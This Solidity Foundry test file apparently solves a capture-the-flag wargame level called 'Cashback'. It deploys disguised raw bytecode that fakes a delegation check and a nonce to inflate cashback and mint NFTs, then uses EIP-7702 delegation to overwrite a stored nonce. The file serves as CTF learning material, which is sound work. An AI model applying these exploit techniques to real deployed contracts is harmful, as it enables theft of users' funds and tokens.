// SPDX-License-Identifier: MIT
pragma solidity 0.8.30;

import {Test} from "forge-std/Test.sol";
import {Cashback, Currency} from "../src/levels/Cashback.sol";
import {CashbackFactory, SuperCashbackNFT, FreedomCoin} from "../src/levels/CashbackFactory.sol";
import {
    CashbackAttack, CashbackAttackBytecodeDeployer, CashbackAttackNonceSetter
} from "../src/attacks/CashbackAttack.sol";

// Level 32: Cashback —— EIP-7702 + 瞬态存储 + 代码伪装
// ① accrueCashback 可直接调（amount 虚报），onlyDelegatedToCashback 只查 msg.sender.code 的第 3-23 字节
//    → 部署"3 字节跳转 + instance 地址 + 攻击逻辑"的伪装合约绕过
// ② isUnlocked/consumeNonce 由 msg.sender 执行 → 伪装合约直接返回 true / 伪造 nonce=10000 → mint NFT
// ③ nonce 存 delegated EOA 的 storage 槽 0x442a...03（ERC1155 layout 占 3 槽）→ nonceSetter 写 9999
// ④ player delegate 到 instance，payWithCashback 消耗 nonce → 10000 → 第二张 NFT（id=uint160(player)）
contract Level32_Cashback_Test is Test {
    CashbackFactory public factory;
    Cashback public instance;
    SuperCashbackNFT public nft;
    FreedomCoin public free;

    address public player;
    uint256 public playerKey;

    Currency constant NATIVE_CURRENCY = Currency.wrap(0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE);

    function setUp() public {
        (player, playerKey) = makeAddrAndKey("Player");
        vm.deal(player, 1 ether);

        factory = new CashbackFactory();
        // 循环部署直到 instance 地址 20 字节全部不含 0x60-0x7F（PUSH 指令）。
        // 原因：伪装前缀的 20 字节地址会被 EVM JUMPDEST 分析器逐字节扫描，
        // 若地址含 PUSH 字节（如 0x78=PUSH25），分析器会跳过后续字节，
        // 导致 [23] 的 5B 不被标记为 JUMPDEST → JUMP InvalidJump。
        instance = Cashback(payable(factory.createInstance(player)));
        while (!_safeDisguiseAddr(address(instance))) {
            factory = new CashbackFactory();
            instance = Cashback(payable(factory.createInstance(player)));
        }
        nft = SuperCashbackNFT(instance.superCashbackNFT());
        free = factory.FREE();

        assertEq(instance.cashbackRates(NATIVE_CURRENCY), 50, "native rate should be 0.5%");
        assertEq(instance.cashbackRates(Currency.wrap(address(free))), 200, "FREE rate should be 2%");
        assertEq(instance.maxCashback(NATIVE_CURRENCY), 1 ether);
        assertEq(instance.maxCashback(Currency.wrap(address(free))), 500 ether);
    }

    function _safeDisguiseAddr(address a) internal pure returns (bool) {
        bytes20 b = bytes20(a);
        for (uint256 i = 0; i < 20; i++) {
            if (uint8(b[i]) >= 0x60 && uint8(b[i]) <= 0x7f) return false;
        }
        return true;
    }

    function test_Solve() public {
        // ===== Phase 1：伪装合约直接刷满 cashback + 第一张 NFT =====

        // 部署代码 = "601756 || <instance 地址> || 5B || 攻击逻辑"：
        // 前 3 字节跳转到 0x17，第 3-23 字节 = instance 地址（骗过 onlyDelegatedToCashback 的 mload(add(code,0x17))）
        bytes memory creationCodePrefix = hex"6104F480600B5F395FF3FE";

        // 官方攻击逻辑字节码（跳转目标已按 0x2B 偏移修补）
        bytes memory runtimeCodeJumpOffset =
            hex"6080604052348015610027575f5ffd5b5060043610610062575f3560e01c806334b151181461006657806349f426501461008157806366a79de0146100b45780638380edb7146100c9575b5f5ffd5b61006e6100d8565b6040519081526020015b60405180910390f35b61008473eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee81565b6040516001600160a01b039091168152602001610078565b6100c76100c23660046103e7565b6100fa565b005b60405160018152602001610078565b5f805460ff166100f557505f805460ff1916600117905561271090565b505f90565b60405163ebc3961360e01b815273eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee6004820152680ad78ebc5ac6200000602482015283906001600160a01b0386169063ebc39613906044015f604051808303815f87803b15801561015d575f5ffd5b505af115801561016f573d5f5f3e3d5ffd5b505060405163ebc3961360e01b81526001600160a01b03848116600483015269054b40b1f852bda0000060248301528816925063ebc3961391506044015f604051808303815f87803b1580156101c3575f5ffd5b505af11580156101d5573d5f5f3e3d5ffd5b5050604080517ff242432a0000000000000000000000000000000000000000000000000000000081523060048201526001600160a01b03868116602483015273eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee6044830152670de0b6b3a7640000606483015260a060848301525f60a483018190529251908a16945063f242432a935060c4808301939282900301818387803b158015610274575f5ffd5b505af1158015610286573d5f5f3e3d5ffd5b50505050846001600160a01b031663f242432a30846102b4856001600160a01b03166001600160a01b031690565b6040517fffffffff0000000000000000000000000000000000000000000000000000000060e086901b1681526001600160a01b0393841660048201529290911660248301526044820152681b1ae4d6e2ef500000606482015260a060848201525f60a482015260c4015f604051808303815f87803b158015610334575f5ffd5b505af1158015610346573d5f5f3e3d5ffd5b50506040517f23b872dd00000000000000000000000000000000000000000000000000000000815230600482018190526001600160a01b0386811660248401526044830191909152861692506323b872dd91506064015f604051808303815f87803b1580156103b3575f5ffd5b505af11580156103c5573d5f5f3e3d5ffd5b505050505050505050565b6001600160a01b03811681146103e4575f5ffd5b50565b5f5f5f5f608085870312156103fa575f5ffd5b8435610405816103d0565b93506020850135610415816103d0565b92506040850135610425816103d0565b91506060850135610435816103d0565b93969295509093505056fea26469706673582212202e0d76d852d9edd94717178973a78702f6bc3071a7ae373162c114f2104e014d64736f6c634300081e0033";

        // 拼接伪装前缀：601756（PUSH 0x17; JUMP）+ instance 地址 + 5B（JUMPDEST）+ 攻击逻辑
        bytes memory runtimeCodeTampered =
            bytes.concat(hex"601756", abi.encodePacked(address(instance)), hex"5B", runtimeCodeJumpOffset);

        CashbackAttackBytecodeDeployer deployer = new CashbackAttackBytecodeDeployer();
        CashbackAttack attackContract =
            CashbackAttack(deployer.deployFromBytecode(bytes.concat(creationCodePrefix, runtimeCodeTampered)));

        // 攻击：直接 accrueCashback 虚报金额 → cashback 拉满 + NFT 1（伪造 nonce=10000）
        attackContract.attack(instance, free, nft, player);

        assertEq(
            instance.balanceOf(player, NATIVE_CURRENCY.toId()),
            1 ether,
            "native cashback should be maxed"
        );
        assertEq(
            instance.balanceOf(player, Currency.wrap(address(free)).toId()),
            500 ether,
            "FREE cashback should be maxed"
        );
        assertEq(nft.balanceOf(player), 1, "player should hold 1 NFT after phase 1");

        // ===== Phase 2：delegated EOA 写 nonce + 第二张 NFT =====

        // ① delegate 到 nonceSetter（同 storage layout），把 player 的 nonce 槽写成 9999
        CashbackAttackNonceSetter nonceSetter = new CashbackAttackNonceSetter();
        vm.signAndAttachDelegation(address(nonceSetter), playerKey);
        vm.prank(player, player);
        CashbackAttackNonceSetter(payable(player)).setNonce(9999);

        // ② delegate 回 instance，payWithCashback 消耗 nonce → 10000 → mint NFT 2（id=uint160(player)）
        // prank 双参：msg.sender 与 tx.origin 都设 player（onlyEOA 要求 sender==origin）
        vm.signAndAttachDelegation(address(instance), playerKey);
        vm.prank(player, player);
        Cashback(payable(player)).payWithCashback(NATIVE_CURRENCY, player, 1);

        // ===== 验证 =====
        assertEq(nft.balanceOf(player), 2, "player should hold 2 NFTs");
        assertEq(nft.ownerOf(uint256(uint160(player))), player, "NFT id=uint160(player) should belong to player");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 32 not cleared"
        );
    }
}
